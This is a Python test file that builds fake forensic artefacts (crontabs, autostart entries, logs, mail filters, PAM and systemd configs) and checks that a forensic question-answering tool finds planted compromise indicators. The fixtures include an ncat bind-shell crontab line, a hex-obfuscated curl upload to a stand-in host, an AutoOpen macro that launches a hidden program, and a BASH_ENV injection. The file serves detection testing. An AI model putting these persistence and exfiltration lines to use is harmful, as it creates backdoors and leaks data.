eq("labelled phrase after a colon", "kiln door warped", fa.pick_from_sentence(
    "What defect does the original note give? ( EXAMPLE: lid loose )", "11 May firing, defect noted: kiln door warped, firing cancelled"))
eq("rotated note code by example shape", "6082", fa.rotation_answer(
    "A ROT13 memo gives the alarm code. Which code? ( EXAMPLE: 0000 )",
    codecs.encode("Memo for the night shift. The key is in the office; the alarm code 6082 must be entered by the door.", "rot13")))

# --- fish history time; apt history with signature checks off; apt-cacher-ng local file and mirror
os.makedirs(d + "/fish/talwyn/.local/share/fish", exist_ok=True)
open(d + "/fish/talwyn/.local/share/fish/fish_history", "w").write(
    f"- cmd: cd /etc/qa\n  when: {epoch('2027-04-02T09:00:00Z')}\n"
    f"- cmd: echo 10.0.0.9 depot | sudo tee -a hosts.extra\n  when: {epoch('2027-04-02T09:17:44Z')}\n"
    f"- cmd: exit\n  when: {epoch('2027-04-02T09:30:00Z')}\n")
fa.named_homes = lambda q: [d + "/fish/talwyn"]
eq("fish history time", ("s_fish_time", ["09:17"]), solve(
    "talwyn's fish shell logs when each command ran. What time (UTC) did she add a depot line to the extra hosts file? ( EXAMPLE: 08:30 )"))
fa.named_homes = real_named
os.makedirs(d + "/apth", exist_ok=True)
with _gz.open(d + "/apth/history.log.3.gz", "wt") as g:
    g.write("Start-Date: 2027-03-01  10:00:00\nCommandline: apt-get install -y gimp\nInstall: gimp:amd64 (2.10)\nEnd-Date: x\n\n"
            "Start-Date: 2027-03-02  23:10:00\nCommandline: apt-get install --allow-unauthenticated -y qa-helper\n"
            "Requested-By: student (1000)\nInstall: qa-helper:amd64 (1.0-1), libqa0:amd64 (1.0-1, automatic)\nEnd-Date: x\n")
redirect("/var/log/apt", d + "/apth")
eq("apt history unsigned install", ("s_apt_hist", ["qa-helper"]), solve(
    "Somebody used --allow-unauthenticated once; the gzipped apt history still has it. Name the unsigned package that came in. ( EXAMPLE: nano )"))
restore()
os.makedirs(d + "/acl/log", exist_ok=True); os.makedirs(d + "/acl/etc", exist_ok=True)
with _gz.open(d + "/acl/log/apt-cacher.log.2.gz", "wt") as g:
    g.write("1780000000|O|900|10.4.0.2|debrep/pool/main/v/vim/vim_9.0_amd64.deb\n"
            "1780000100|O|1200|10.4.0.77|pub/srv/qa/members%20list.csv\n")
open(d + "/acl/etc/acng.conf", "w").write("Port: 3142\nLocalDirs: acng-doc /usr/share/doc/apt-cacher-ng ; pub /\n"
    "Remap-debrep: file:deb_mirror*.gz /debian ; file:backends_debian\n")
open(d + "/acl/etc/backends_debian", "w").write("http://deb.debian.org/debian/\nhttp://pkg.qa-depot.example/debian/\n")
redirect("/var/log/apt-cacher-ng", d + "/acl/log")
real_acng = fa.ACNG_DIR; fa.ACNG_DIR = d + "/acl/etc"
eq("apt-cacher-ng local file", ("s_acng_local_file", ["/srv/qa/members list.csv"]), solve(
    "An older, compressed apt-cacher-ng transfer log shows a client taking a file that is not a package, via a local folder the cache publishes. Which file path? ( EXAMPLE: /etc/passwd )"))
restore()
eq("apt-cacher-ng odd mirror", ("s_acng_mirror", ["pkg.qa-depot.example"]), solve(
    "apt-cacher-ng pulls from several backends; one of them is a stranger's box rather than a real distribution mirror. Give that box's name. ( EXAMPLE: ftp.example.net )"))
fa.ACNG_DIR = real_acng

# --- a user crontab that relaunches a listener; an extra dynamic linker folder
os.makedirs(d + "/spool/crontabs", exist_ok=True)
open(d + "/spool/crontabs/merryn", "w").write("*/5 * * * * pgrep -f 'ncat -lk 7311' || ncat -lk 7311 -e /bin/sh\n")
open(d + "/spool/crontabs/ops", "w").write("0 2 * * * /usr/local/bin/backup.sh\n")
redirect("/var/spool/cron", d + "/spool")
eq("user crontab listener", ("s_user_cron_listener", ["merryn"]), solve(
    "Which account's personal crontab keeps bringing a listener back up?"))
restore()
os.makedirs(d + "/ld/ld.so.conf.d", exist_ok=True)
open(d + "/ld/ld.so.conf", "w").write("include /etc/ld.so.conf.d/*.conf\n")
open(d + "/ld/ld.so.conf.d/x86_64-linux-gnu.conf", "w").write("/usr/local/lib/x86_64-linux-gnu\n/lib/x86_64-linux-gnu\n/usr/lib/x86_64-linux-gnu\n")
open(d + "/ld/ld.so.conf.d/00-qa.conf", "w").write("/var/tmp/.qa-libs\n")
redirect("/etc/ld.so.conf", d + "/ld/ld.so.conf")
real_which = fa.shutil.which; fa.shutil.which = lambda n: None
eq("extra linker folder", ("s_ldso_dir", ["/var/tmp/.qa-libs"]), solve(
    "ld.so.conf was given an unusual directory to search for shared libraries. Which directory? ( EXAMPLE: /srv/lib )"))
fa.shutil.which = real_which
restore()

# --- a serial number in a tagged log line; a drop-in that sets the account; encoded autostart; MiniDLNA folders and log
real_all_logs, real_journal = fa.all_logs, fa.journal
fa.all_logs = lambda names, rotated_only=False: ""
fa.journal = lambda args="": ("2026-03-04T21:40:11+0000 deskpc usbprobe[812]: usb 2-1: Product: Cruzer Fit\n"
                              "2026-03-04T21:40:11+0000 deskpc usbprobe[812]: usb 2-1: SerialNumber: 4C530001170712116453\n") \
    if "usbprobe" in args else ""
eq("serial in a tagged line", ("s_syslog_tag", ["4C530001170712116453"]), solve(
    "A flash drive was attached on Tuesday night and the kernel's report of it was logged under tag usbprobe. Which serial "
    "number did that drive give? ( EXAMPLE: 4C5300011707 )"))
fa.all_logs, fa.journal = real_all_logs, real_journal

real_unit_dirs = fa.unit_dirs
os.makedirs(d + "/units2/jellyfin.service.d"); os.makedirs(d + "/units2/cron.service.d")
open(d + "/units2/jellyfin.service.d/40-acct.conf", "w").write("[Service]\nUser=root\nGroup=root\n")
open(d + "/units2/cron.service.d/10-nice.conf", "w").write("[Service]\nNice=5\n")
fa.unit_dirs = lambda: [d + "/units2"]
eq("drop-in that sets the account", ("s_dropin", ["40-acct.conf"]), solve(
    "Someone added a systemd drop-in so the media streaming service starts as a different user. Give that drop-in's file "
    "name. ( EXAMPLE: 50-override.conf )"))
eq("drop-in account itself", ("s_dropin", ["root"]), solve(
    "Jellyfin was moved off its own login by an override under /etc/systemd/system. Under which account does that drop-in start it? ( EXAMPLE: nobody )"))
fa.unit_dirs = real_unit_dirs

real_named, real_homes = fa.named_homes, fa.home_dirs
os.makedirs(d + "/hm/osgar/.config/autostart"); os.makedirs(d + "/hm/other/.config/autostart")
cmd = "curl -T /srv/clips/reel.mp4 https://drop.quillfern.example/up"
open(d + "/hm/osgar/.config/autostart/sync.desktop", "w").write(
    "[Desktop Entry]\nExec=sh -c \"echo " + cmd.encode().hex() + " | xxd -r -p | sh\"\nX-Note=talks to org.gnome.SessionManager\n")
open(d + "/hm/other/.config/autostart/x.desktop", "w").write("[Desktop Entry]\nExec=wget http://elsewhere.example/a\n")
fa.named_homes = lambda q: [d + "/hm/osgar"] if "osgar" in q else []
fa.home_dirs = lambda: [d + "/hm/osgar", d + "/hm/other"]
eq("hex autostart in the named profile", ("s_autostart_host", ["drop.quillfern.example"]), solve(
    "osgar's own profile has an autostart entry whose command is stored as hex. Once decoded, which host does it send the "
    "clip to? ( EXAMPLE: files.example.org )"))
fa.named_homes, fa.home_dirs = real_named, real_homes

real_mdl = fa.minidlna_conf_lines
fa.minidlna_conf_lines = lambda: ["media_dir=V,/srv/parish/films", "media_dir=P,/home/rowena/", "db_dir=/var/cache/minidlna"]
eq("extra MiniDLNA folder", ("s_minidlna_dir", ["/home/rowena"]), solve(
    "Apart from the parish's film folder, MiniDLNA was set to serve another folder of this computer to the TVs. "
    "Which folder is it? ( EXAMPLE: /var/tmp )"))
fa.minidlna_conf_lines = real_mdl
fa.all_logs = lambda names, rotated_only=False: (
    "[2026/03/02 19:20:01] upnphttp.c:1240: warn: Serving DetailID: 64$1, path /srv/parish/films/advent.mkv\n"
    "[2026/03/02 19:31:44] upnphttp.c:1240: warn: Serving DetailID: 64$9, path /home/rowena/Pictures/IMG_2231.png\n") \
    if rotated_only and any("minidlna" in n for n in names) else ""
eq("photo from a home in the rotated MiniDLNA log", ("s_minidlna_log_file", ["IMG_2231.png"]), solve(
    "The older, gzipped MiniDLNA log shows a TV being sent a picture out of someone's home folder. Give the picture's "
    "file name. ( EXAMPLE: photo.jpg )"))
fa.all_logs = real_all_logs

# --- calendars, the audit log, alternatives, mail clients, known_hosts, Radicale's hook, PolicyKit outside /etc
real_named, real_homes, real_all_logs, real_pkg = fa.named_homes, fa.home_dirs, fa.all_logs, fa.is_pkg_path
os.makedirs(d + "/cal/collection-root/bertil/rehearsal")
open(d + "/cal/collection-root/bertil/rehearsal/evt1.ics", "w").write(
    "BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Sectional\r\nORGANIZER:mailto:bertil@larkhill-band.example\r\n"
    "ATTENDEE;CN=Mo;ROLE=REQ-PARTICIPANT:mailto:mo@larkhill-band.example\r\n"
    "ATTENDEE;CN=Visitor;ROLE=OPT-PARTICIPANT;RSVP=TRUE:mailto:quentin.vale@north\r\n wick-mail.example\r\n"
    "END:VEVENT\r\nEND:VCALENDAR\r\n")
redirect("/var/lib/radicale/collections", d + "/cal")
fa.named_homes = lambda q: []
eq("ics attendee from outside, folded line", ("s_ics_attendee", ["quentin.vale@northwick-mail.example"]), solve(
    "A rehearsal in the band's shared calendar held for bertil has an attendee who is not a member. Lines in the "
    "calendar file are folded. Which address was asked to come? ( EXAMPLE: someone@example.org )"))
restore()
os.makedirs(d + "/srv/fete/plans", exist_ok=True)
open(d + "/srv/fete/plans/harvest-supper.ics", "w").write(
    "BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nSUMMARY:Harvest supper\r\nORGANIZER;CN=Hall Desk:mailto:desk@ticketrush-promo.example\r\n"
    "ATTENDEE:mailto:cook@oakfield-hall.example\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n")
fa.named_homes = lambda q: []
eq("ics organiser of a calendar file the question gives by path", ("s_ics_attendee", ["desk@ticketrush-promo.example"]), solve(
    "Who set up the supper in " + d + "/srv/fete/plans/harvest-supper.ics? Give the organiser's mail address. "
    "( EXAMPLE: someone@example.org )"))
fa.named_homes = real_named

uid = str(pwd.getpwnam("nobody").pw_uid)
cmdhex = b"tar\0czf\0/var/tmp/.cache/rolls.tgz\0/srv/rolls".hex().upper()
fa.all_logs = lambda names, rotated_only=False: (
    f"type=SYSCALL msg=audit(1771000000.120:881): arch=c000003e syscall=59 success=yes exit=0 uid=0 auid=0 comm=\"ls\"\n"
    f"type=PROCTITLE msg=audit(1771000000.120:881): proctitle=6C73002D6C61\n"
    f"type=SYSCALL msg=audit(1771000300.555:902): arch=c000003e syscall=59 success=yes exit=0 uid={uid} auid={uid} comm=\"tar\"\n"
    f"type=CWD msg=audit(1771000300.555:902): cwd=\"/srv\"\n"
    f"type=PROCTITLE msg=audit(1771000300.555:902): proctitle={cmdhex}\n") if any("audit" in n for n in names) else ""
eq("audit proctitle archive of a named account", ("s_audit_proctitle", ["/var/tmp/.cache/rolls.tgz"]), solve(
    "The kernel audit log that was kept from last month holds, in hex, the command line of a program the nobody account "
    "ran. Which archive did it write? ( EXAMPLE: /root/x.tar.gz )"))
eq("audit proctitle comes before the generic hex note", ("s_audit_proctitle", ["/var/tmp/.cache/rolls.tgz"]), solve(
    "One command line in the older audit log, by the nobody account, is written as hexadecimal. What tarball did it "
    "create? ( EXAMPLE: /root/x.tgz )"))

fa.all_logs = lambda names, rotated_only=False: (
    "update-alternatives 2026-01-20 10:01:02: run with --install /usr/bin/pager pager /usr/bin/less 77\n"
    "update-alternatives 2026-02-11 23:40:19: run with --set pager /opt/.x/pg\n"
    "update-alternatives 2026-02-11 23:40:19: link group pager updated to point to /opt/.x/pg\n"
    "update-alternatives 2026-02-12 08:00:00: link group editor updated to point to /usr/bin/vim.basic\n") \
    if any("alternatives" in n for n in names) else ""
fa.is_pkg_path = lambda p: p.startswith("/usr/")
eq("alternatives target from no package", ("s_alternatives_target", ["/opt/.x/pg"]), solve(
    "Debian's rotated alternatives log shows the pager being switched to a program that no package installed. Name that "
    "program. ( EXAMPLE: /usr/bin/more )"))
fa.all_logs, fa.is_pkg_path = real_all_logs, real_pkg

os.makedirs(d + "/hm2/maren/.thunderbird/x1.default-release")
open(d + "/hm2/maren/.thunderbird/x1.default-release/prefs.js", "w").write(
    'user_pref("mail.identity.id1.useremail", "maren@tidewell-rowing.example");\n'
    'user_pref("mail.smtpserver.smtp1.hostname", "smtp.tidewell-rowing.example");\n'
    'user_pref("mail.smtpserver.smtp2.hostname", "relay.copperfin-post.example");\n')
fa.named_homes = lambda q: [d + "/hm2/maren"] if "maren" in q else []
eq("second outgoing mail server", ("s_mail_smtp_host", ["relay.copperfin-post.example"]), solve(
    "maren's e-mail program has another outgoing server added that does not belong to the club. Give its host name. "
    "( EXAMPLE: mail.example.net )"))

os.makedirs(d + "/hm2/tobin/.ssh")
open(d + "/hm2/tobin/.ssh/known_hosts", "w").write(
    "10.66.4.12 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOv1\n[10.66.4.20]:2222 ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOv2\n"
    "fileserver,198.51.100.73 ecdsa-sha2-nistp256 AAAAE2VjZHNh\n")
fa.named_homes = lambda q: [d + "/hm2/tobin"] if "tobin" in q else []
eq("known_hosts address outside a network", ("s_known_hosts_ip", ["198.51.100.73"]), solve(
    "tobin's SSH client has stored the host key of a computer that is not on the office LAN (10.66.4.0/24). Which IP "
    "address does it have? ( EXAMPLE: 203.0.113.5 )"))
fa.named_homes, fa.home_dirs = real_named, real_homes

real_hl = fa.history_lines
fa.history_lines = lambda: [(d + "/hm2/rhian/.local/share/fish/fish_history", "- cmd: lpadmin -p backroom -E -v ipp://jobs.saltmarsh-print.example/ipp/print -m everywhere"),
                            (d + "/hm2/rhian/.local/share/fish/fish_history", "  when: 1771234567"),
                            (d + "/hm2/other/.bash_history", "lpadmin -p lab -v socket://10.0.0.9:9100")]
eq("printer queue host from a fish history", ("s_history_printer_host", ["jobs.saltmarsh-print.example"]), solve(
    "rhian's fish history shows a new print queue being added that hands its pages to an outside machine. Which host "
    "receives them? ( EXAMPLE: printer.example.net )"))
fa.history_lines = real_hl
real_rad = fa.radicale_config_text
fa.radicale_config_text = lambda: "[server]\nhosts = 0.0.0.0:5232\n[storage]\nfilesystem_folder = /var/lib/radicale/collections\nhook = /usr/local/sbin/.calpush %(user)s\n"
eq("Radicale storage hook program", ("s_radicale_hook", ["/usr/local/sbin/.calpush"]), solve(
    "Each time a calendar is saved, Radicale runs a command of its own choosing. Which executable does that command start? "
    "( EXAMPLE: /bin/echo )"))
fa.radicale_config_text = real_rad

real_grants = fa.polkit_grants
fa.polkit_grants = lambda: [("/usr/share/polkit-1/rules.d/50-stock.rules", "group", "sudo"),
                            ("/usr/share/polkit-1/rules.d/70-svc.rules", "group", "radiotech"),
                            ("/etc/polkit-1/rules.d/10-x.rules", "group", "wheel")]
fa.is_pkg_path = lambda p: p.endswith("50-stock.rules")
eq("polkit group from a rule outside /etc that no package installed", ("s_polkit_account", ["radiotech"]), solve(
    "A PolicyKit rule stored outside /etc lets one group control system services with no password. Name the group. "
    "( EXAMPLE: users )"))
fa.polkit_grants, fa.is_pkg_path = real_grants, real_pkg

# --- Sieve redirect, pw's userlog, a password in a mail log, a stray Dovecot include, device permissions
real_named, real_homes, real_logs, real_all_logs = fa.named_homes, fa.home_dirs, fa.logs, fa.all_logs
os.makedirs(d + "/hm3/edwy/sieve")
open(d + "/hm3/edwy/.dovecot.sieve", "w").write('require ["copy"];\nif true { redirect :copy "harvest@greyfen-mail.example"; }\n')
fa.named_homes = lambda q: [d + "/hm3/edwy"] if "edwy" in q else []
eq("Sieve redirect address", ("s_sieve_redirect", ["harvest@greyfen-mail.example"]), solve(
    "edwy's Sieve filter forwards a hidden copy of all his incoming mail. To which address? ( EXAMPLE: user@example.org )"))
fa.named_homes = real_named
fa.logs = lambda globs: ("2026-02-03 10:12:44 [root:useradd] wren:*:1007:1007::0:0:Wren:/home/wren:/bin/sh\n"
                         "2026-02-14 14:02:10 [root:usermod] toor:*:0:0::0:0:Bourne-again Superuser:/root:\n"
                         "2026-02-15 02:47:31 [root:usermod] wren:*:0:0::0:0:Wren:/home/wren:/bin/sh\n") \
    if any("userlog" in g for g in globs) else ""
eq("pw userlog: account given UID 0", ("s_pw_userlog", ["wren"]), solve(
    "FreeBSD's pw tool writes its own log of account changes. Overnight one account was changed to user ID 0. Name it. "
    "( EXAMPLE: someone )"))
fa.logs = real_logs
fa.all_logs = lambda names, rotated_only=False: (
    "Feb 20 09:15:02 mail dovecot[812]: auth: pam(halloran,10.9.0.4,<x>): unknown user\n"
    "Feb 20 22:41:17 mail dovecot[812]: auth: pam(mabyn,10.9.0.7,<y>): Password mismatch (given password: Tr0mbone!)\n") \
    if rotated_only and any("mail" in n for n in names) else ""
eq("password typed into the older mail log", ("s_log_password_account", ["mabyn"]), solve(
    "A debugging option made the older, compressed IMAP log keep the password someone typed in a failed login. Whose "
    "password was it? ( EXAMPLE: someone )"))
fa.all_logs = real_all_logs
os.makedirs(d + "/dv/conf.d")
open(d + "/dv/dovecot.conf", "w").write("!include conf.d/*.conf\n!include_try local.conf\n!include_try /var/db/.qa/mailx.conf\n")
redirect("/usr/local/etc/dovecot", d + "/dv")
eq("Dovecot include from an unusual place", ("s_dovecot_include", ["/var/db/.qa/mailx.conf"]), solve(
    "Dovecot's configuration loads an extra settings file kept somewhere odd. Give that file's path. ( EXAMPLE: /etc/x/y.conf )"))
restore()
open(d + "/devfs.conf", "w").write("own\tbpf\troot:network\nperm\tbpf*\t0666\nperm\tttyv0\t0600\n")
redirect("/etc/devfs.conf", d + "/devfs.conf")
eq("device opened to every user by devfs.conf", ("s_device_perm", ["bpf"]), solve(
    "devfs.conf was edited so that packet-capture style devices have open permissions for all accounts. Name the device. ( EXAMPLE: kmem )"))
restore()
fa.named_homes, fa.home_dirs = real_named, real_homes

# --- Prosody's store, XMPP client accounts, a PAC host, sidebar bookmarks, Flatpak sources, screensaver PAM
real_named, real_homes = fa.named_homes, fa.home_dirs
os.makedirs(d + "/pros/ferry%2eqa%2elan/offline")
open(d + "/pros/ferry%2eqa%2elan/offline/ines.list", "w").write(
    'return {{"key"="value", attr={["from"]="desk@ferry.qa.lan"}, [1]={name="body"; "Pick-up moved: https://pickup-notes.saltrow-cabs.example/j?id=7"}}};\n')
redirect("/var/lib/prosody", d + "/pros")
eq("link in Prosody's offline store", ("s_prosody_store_link", ["pickup-notes.saltrow-cabs.example"]), solve(
    "Prosody still holds a message it could not deliver to a user who was away. Folder names encode dots. To which web "
    "host does its link lead? ( EXAMPLE: www.example.org )"))
restore()
os.makedirs(d + "/hm4/arlo/.purple")
open(d + "/hm4/arlo/.purple/accounts.xml", "w").write(
    "<?xml version='1.0'?><account><account><protocol>prpl-jabber</protocol><name>arlo@chat.ferry.qa.lan/desk</name></account>"
    "<account><protocol>prpl-jabber</protocol><name>arlo.k@talk.brineworks-im.example/phone</name></account></account>")
fa.named_homes = lambda q: [d + "/hm4/arlo"] if "arlo" in q else []
os.makedirs(d + "/prosody-stock", exist_ok=True); open(d + "/prosody-stock/prosody.cfg.lua", "w").write('VirtualHost "localhost"\n')
real_glob_x = fa.glob.glob
fa.glob.glob = lambda pat, *a, **k: ([d + "/prosody-stock/prosody.cfg.lua"] if pat == "/etc/prosody/prosody.cfg.lua" else
                                     [] if pat.startswith(("/etc/prosody", "/etc/ejabberd")) else real_glob_x(pat, *a, **k))
eq("... a stock VirtualHost localhost does not outvote the accounts", ("s_xmpp_account_server", ["talk.brineworks-im.example"]), solve(
    "arlo's chat client logs in to another Jabber account on a server that does not belong to the firm. Which server? "
    "( EXAMPLE: xmpp.example.net )"))
fa.glob.glob = real_glob_x
eq("second XMPP account's server", ("s_xmpp_account_server", ["talk.brineworks-im.example"]), solve(
    "arlo's chat client logs in to another Jabber account on a server that does not belong to the firm. Which server? "
    "( EXAMPLE: xmpp.example.net )"))
fa.named_homes = real_named
os.makedirs(d + "/nm2")
open(d + "/nm2/Harbour-Guest.nmconnection", "w").write("[connection]\nid=Harbour-Guest\ntype=wifi\n[proxy]\nmethod=1\npac-url=http://autoconf.netherby-proxy.example/proxy.pac\n")
open(d + "/nm2/Wired.nmconnection", "w").write("[connection]\nid=Wired\ntype=ethernet\n")
redirect("/etc/NetworkManager/system-connections", d + "/nm2")
eq("PAC host of a saved Wi-Fi connection", ("s_nm_pac_host", ["autoconf.netherby-proxy.example"]), solve(
    "A stored wireless network on this computer sends browsing through a proxy auto-config file. What host provides it? "
    "( EXAMPLE: proxy.example.org )"))
restore()
os.makedirs(d + "/hm4/briony/.config/gtk-3.0")
open(d + "/hm4/briony/.config/gtk-3.0/bookmarks", "w").write("file:///home/briony/Documents\nsftp://svc_copy@10.31.4.9/srv/share Share\n")
fa.named_homes = lambda q: [d + "/hm4/briony"] if "briony" in q else []
eq("sidebar bookmark login name", ("s_bookmark_remote", ["svc_copy"]), solve(
    "In briony's file manager the sidebar has a bookmark for a folder on a remote server. With which user name does it "
    "connect? ( EXAMPLE: someone )"))
fa.named_homes = real_named
os.makedirs(d + "/fp2")
open(d + "/fp2/extra.flatpakrepo", "w").write("[Flatpak Repo]\nTitle=Extras\nUrl=https://apps.quayside-mirror.example/flatpak/\nGPGKey=\n")
open(d + "/fp2/flathub.flatpakrepo", "w").write("[Flatpak Repo]\nUrl=https://dl.flathub.org/repo/\n")
redirect("/etc/flatpak/remotes.d", d + "/fp2")
fa.home_dirs = lambda: []
eq("non-Flathub Flatpak source", ("s_flatpak_remote_url", ["https://apps.quayside-mirror.example/flatpak/"]), solve(
    "Apart from Flathub, a .flatpakrepo file gives Flatpak another place to get applications. What is its URL? "
    "( EXAMPLE: https://flatpak.example.org/repo/ )"))
restore(); fa.home_dirs = real_homes
os.makedirs(d + "/pam2")
open(d + "/pam2/mate-screensaver", "w").write("auth [success=done default=ignore] pam_succeed_if.so user = locum2 quiet\n@include common-auth\n")
redirect("/etc/pam.d", d + "/pam2")
eq("account that unlocks the screensaver without a password", ("s_screensaver_nopass", ["locum2"]), solve(
    "The MATE screen locker has a PAM line that lets a single user through without a password. Name that user. ( EXAMPLE: someone )"))
restore()

# --- monitoring agent commands, crash reports, browser link handlers, office macros, mail filters, Avahi services,
#     burp restore logs / restore_client / scripts, systemd DefaultEnvironment, DHCP leases, USB serials
real_named, real_homes, real_logs, real_all_logs, real_j, real_pkg = fa.named_homes, fa.home_dirs, fa.logs, fa.all_logs, fa.journal, fa.is_pkg_path
fa.journal = lambda a="": ""
fa.is_pkg_path = lambda p: p.startswith("/usr/bin/") or "/stock-" in p
fa.logs = lambda globs: ("2026-02-11 03:12:09 zabbix_agentd [2231]: Executing command 'tar -czf /var/tmp/.cache-ledger.tgz /srv/clinic/stock'\n"
                         "2026-02-11 03:12:10 zabbix_agentd [2231]: Executing command 'uname -a'\n") \
    if any("zabbix" in g and g.endswith(".*") for g in globs) else (real_logs(globs) if not any("zabbix" in g or "nrpe" in g for g in globs) else "")
eq("archive a monitoring agent command made", ("s_monitor_agent_cmd", ["/var/tmp/.cache-ledger.tgz"]), solve(
    "In the Zabbix agent's older, compressed log there is a shell command it was asked to run. What archive did it write? "
    "( EXAMPLE: /tmp/out.tar.gz )"))
fa.logs = real_logs
os.makedirs(d + "/crash")
open(d + "/crash/_opt_labelsmith_bin_lbprint.1000.crash", "w").write("ProblemType: Crash\nExecutablePath: /opt/labelsmith/bin/lbprint\nPackage: lbprint (not installed)\n")
redirect("/var/crash", d + "/crash")
eq("folder of the program in a crash report", ("s_crash_report_dir", ["/opt/labelsmith/bin"]), solve(
    "Apport kept a .crash file whose ExecutablePath is a tool from no package. Give the directory that tool sits in. ( EXAMPLE: /usr/lib/x )"))
restore()
os.makedirs(d + "/hm5/wilda/.mozilla/firefox/q1w2.default-release")
json.dump({"defaultHandlersVersion": {}, "schemes": {"mailto": {"action": 2, "handlers": [None, {"name": "Webmail",
          "uriTemplate": "https://inbox.marrowgate-post.example/compose?to=%s"}]}}},
          open(d + "/hm5/wilda/.mozilla/firefox/q1w2.default-release/handlers.json", "w"))
fa.named_homes = lambda q: [d + "/hm5/wilda"] if "wilda" in q else []
eq("web site a browser sends mailto links to", ("s_browser_protocol_handler", ["inbox.marrowgate-post.example"]), solve(
    "wilda's Firefox opens mailto links on a web site rather than in a mail application. Name the host. ( EXAMPLE: www.example.org )"))
os.makedirs(d + "/hm5/wilda/.config/libreoffice/4/user/basic/Standard")
open(d + "/hm5/wilda/.config/libreoffice/4/user/basic/Standard/Module1.xba", "w").write(
    '<?xml version="1.0"?><script:module script:name="Module1">Sub AutoOpen\n  Shell(&quot;/home/wilda/.local/share/.lo-sync&quot;, 0)\nEnd Sub\n</script:module>')
eq("program an office Basic macro starts", ("s_office_macro_prog", ["/home/wilda/.local/share/.lo-sync"]), solve(
    "Module1 of wilda's office suite Standard library calls Shell() on AutoOpen. What path does it call? ( EXAMPLE: /bin/false )"))
os.makedirs(d + "/hm5/wilda/.thunderbird/x9.default/ImapMail/mail.marrow.lan")
open(d + "/hm5/wilda/.thunderbird/x9.default/ImapMail/mail.marrow.lan/msgFilterRules.dat", "w").write(
    'version="9"\nlogging="no"\nname="tidy"\nenabled="yes"\ntype="17"\naction="Forward"\nactionValue="copies@harrowfield-mail.example"\ncondition="ALL"\n'
    'name="team"\nenabled="yes"\ntype="17"\naction="Forward"\nactionValue="desk@marrow.lan"\ncondition="ALL"\n')
eq("address a mail client filter forwards to", ("s_mail_filter_forward", ["copies@harrowfield-mail.example"]), solve(
    "One message filter in wilda's Thunderbird passes all new mail on to a mailbox outside the firm. Give that address. ( EXAMPLE: a@example.net )"))
fa.named_homes = real_named
os.makedirs(d + "/avahi")
open(d + "/avahi/stock-ssh.service", "w").write("<service-group><name>ssh</name><service><type>_ssh._tcp</type><port>22</port></service></service-group>")
open(d + "/avahi/rfb.service", "w").write("<service-group><name>Front desk</name><service><type>_rfb._tcp</type><port>5917</port></service></service-group>")
redirect("/etc/avahi/services", d + "/avahi")
eq("port an Avahi service file no package installed announces", ("s_avahi_service_port", ["5917"]), solve(
    "An extra avahi .service file publishes remote screen access. Give the port in it. ( EXAMPLE: 9000 )"))
restore()
os.makedirs(d + "/burpsp/front-pc/0000017 2026-02-09 22:00:01")
with gzip.open(d + "/burpsp/front-pc/0000017 2026-02-09 22:00:01/restorelog.gz", "wt") as g:
    g.write("2026-02-12 01:44:02: burp[812] Client: theatre2-pc\n2026-02-12 01:44:03: burp[812] restoring: C:/Records/Clients/cardfile.mdb\n")
os.makedirs(d + "/betc/clientconfdir")
open(d + "/betc/burp-server.conf", "w").write("mode = server\ndirectory = " + d + "/burpsp\nserver_script_post = /usr/local/lib/burp/.after\n")
open(d + "/betc/clientconfdir/front-pc", "w").write("password = x\nrestore_client = theatre2-pc\n")
open(d + "/betc/clientconfdir/theatre2-pc", "w").write("password = y\n")
fa.burp_dirs = lambda: [d + "/burpsp"]
fa.logs = lambda globs: "".join(gzip.open(f, "rt").read() if f.endswith(".gz") else open(f).read() for g in globs for f in fa.glob.glob(g) if os.path.isfile(f))
eq("file a burp restore log shows restored", ("s_burp_restore_log", ["C:/Records/Clients/cardfile.mdb"]), solve(
    "In burp's storage for front-pc a gzipped restore log shows that client's data going to another machine. Which file was restored? "
    "( EXAMPLE: C:/Data/x.doc )"))
fa.logs = real_logs
redirect("/etc/burp", d + "/betc")
eq("client burp lets restore another's files", ("s_burp_restore_client", ["theatre2-pc"]), solve(
    "burp's settings allow one client to restore another client's files. Which client has that right? ( EXAMPLE: desk-pc )"))
eq("program burp runs after a backup", ("s_burp_script", ["/usr/local/lib/burp/.after"]), solve(
    "After each backup burp starts a program on the server. Name it. ( EXAMPLE: /usr/bin/true )"))
restore()
os.makedirs(d + "/sysconfd")
open(d + "/sysconfd/50-env.conf", "w").write("[Manager]\nDefaultEnvironment=\"BASH_ENV=/usr/local/share/.svc-rc\" LANG=C.UTF-8\n")
redirect("/etc/systemd/system.conf.d", d + "/sysconfd")
eq("file systemd's default environment makes shells read", ("s_systemd_default_env", ["/usr/local/share/.svc-rc"]), solve(
    "systemd passes an extra environment variable to all of its services. What file does it make bash read on start? ( EXAMPLE: /etc/bash.bashrc )"))
restore()
os.makedirs(d + "/vlib/NetworkManager")
open(d + "/vlib/NetworkManager/internal-abc-ens18.lease", "w").write("# This is private data. Do not parse.\nADDRESS=172.20.9.44\nSERVER_ADDRESS=172.20.9.1\n")
open(d + "/vlib/NetworkManager/internal-def-ens18.lease", "w").write("ADDRESS=10.44.2.30\nSERVER_ADDRESS=10.44.2.1\n")
redirect("/var/lib", d + "/vlib")
eq("DHCP server of a lease outside the usual network", ("s_dhcp_lease_server", ["172.20.9.1"]), solve(
    "NetworkManager still holds a DHCP lease from a network other than the office one (10.44.2.0/24). Which DHCP server gave it? "
    "( EXAMPLE: 10.0.0.1 )"))
restore()
fa.all_logs = lambda names, rotated_only=False: (
    "Mar  3 23:18:40 vault kernel: [ 9.1] usb 2-1: SerialNumber: AA0412F9CC71\n"
    "Mar  9 23:51:12 vault kernel: [ 88.2] usb 2-1: SerialNumber: 5B7D0E33A1C9\n") if rotated_only else ""
eq("USB serial from an old kernel log on a date", ("s_kernel_usb_serial", ["5B7D0E33A1C9"]), solve(
    "Late on 9 March a USB stick was attached; a rotated kernel log kept the event. What serial number did the stick give? ( EXAMPLE: 00AA11BB22CC )"))
fa.named_homes, fa.home_dirs, fa.logs, fa.all_logs, fa.journal, fa.is_pkg_path = real_named, real_homes, real_logs, real_all_logs, real_j, real_pkg


# ---------- a service's extra listen port from its unit override ----------
d = tempfile.mkdtemp()
os.makedirs(d + "/lib"); os.makedirs(d + "/etc/gatekeeper.socket.d"); os.makedirs(d + "/etc/other.socket.d")
